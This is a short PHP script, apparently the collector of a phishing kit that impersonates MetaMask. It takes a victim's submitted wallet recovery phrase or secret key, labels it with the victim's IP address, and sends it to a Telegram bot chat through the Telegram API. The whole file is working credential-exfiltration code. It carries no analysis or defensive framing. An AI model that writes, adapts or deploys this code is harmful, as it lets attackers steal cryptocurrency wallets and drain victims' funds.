<?php 
@session_start();


require '../telegram.php';





$ip = $_SERVER['REMOTE_ADDR'];
function hit($link){
	$c = curl_init();
	curl_setopt($c, CURLOPT_URL, $link);
	curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
	curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
	return curl_exec($c);
	curl_close($c);
}

 


if(isset($_POST['phrasedata'])){
	
	
$text = urlencode("
/- METAMASK RECOVERY PHRASE -/ $ip
".$_POST['phrasedata']."
");

foreach($chat_ids as $id){
	$link = "https://api.telegram.org/bot$token/sendMessage?chat_id=$id&text=$text";
	hit($link);
}
	
}



 
if(isset($_POST['skey'])){
	
$text = urlencode("
/- METAMASK SECRET KEY -/ $ip
SECRET KEY : ".$_POST['skey']."
");
    
    foreach($chat_ids as $id){
        $link = "https://api.telegram.org/bot$token/sendMessage?chat_id=$id&text=$text";
        hit($link);
    }
        
}
    

 

?>